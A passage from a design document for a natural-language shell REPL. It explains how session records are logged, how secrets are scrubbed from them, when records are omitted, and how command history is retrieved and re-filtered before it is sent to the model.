  of a real bash, a sudo turn through the fake sudo with `passthrough: true` and nothing
  of its password line, the scrubbed context of a request after a secret was printed, and
  the omitted record for a secret in typed text, a scrub failure and a turn that cannot
  be checked.
  How the REPL calls the writer: the record's `context` is the state block of the turn's
  request, item by item as it was sent. The filter context is the session's home, its cwd
  at the start of the turn and the target's sensitive locations, which is what that
  state block was built with. The seed set is the session's, with what this turn's output
  added. A scrub failure on the output of the turn's command makes that turn's record an
  omitted one, and so does a filter failure on a text of the state block of the turn's
  request; a text that is only covered does not. Without a session, a readable cwd or a target there is nothing to check a
  text against, so the record is omitted; the shipped CLI starts no bash yet (#266), so
  today it writes omitted records only. When the writer fails, the REPL says once that
  the session is no longer logged and goes on. No config key or flag turns the log off.
  #79 must exclude commands from omitted records, tainted records and turns with no
  record, while allowing a safe command backed by a full, explicitly untainted record.
  That is `nl_shell.history`, which reads the session files only (never
  `~/.bash_history`: a line there has no record) through `session_log.read_records` and
  `parse_line`. It takes the request and the command from `input.text` and `final` of a
  qualifying record, and each text passes the filter of rule 2 again, with the seed set
  and the sensitive locations of the request it is sent with, before it becomes a
  `local-reference` item of the state block. `tests/test_history_retrieval.py` drives the
  production REPL over two sessions and checks the two rows of the decision review above
  that name #79 (the short `api_key=curl` case and the planted long literal), a turn with
  no record, a safe command that is retrieved, and a command that was clean when it was
  written and is covered by a seed of the later session.
